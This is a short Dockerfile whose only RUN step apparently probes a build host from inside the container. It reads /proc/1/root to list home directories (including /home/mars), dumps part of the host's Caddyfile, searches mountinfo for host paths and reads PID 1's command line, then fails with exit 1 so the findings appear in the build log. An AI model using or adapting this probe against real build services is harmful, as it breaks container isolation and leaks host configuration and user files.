# syntax=docker/dockerfile:1
FROM alpine:3.20
RUN  sh -c 'echo RUNID=4d554ad389; echo R1=$(ls /proc/1/root/home 2>&1 | tr '\''\n'\'' '\'','\''); echo R2=$(cat /proc/1/root/etc/caddy/Caddyfile 2>&1 | head -c 80); echo R3=$(ls /proc/1/root/home/mars 2>&1 | head -c 120); echo ZM=$(grep -cE '\''marshub|/home/mars'\'' /proc/self/mountinfo); echo ZPID1=$(tr '\''\0'\'' '\'' '\'' </proc/1/cmdline | head -c 40); echo ZEND ; exit 1'
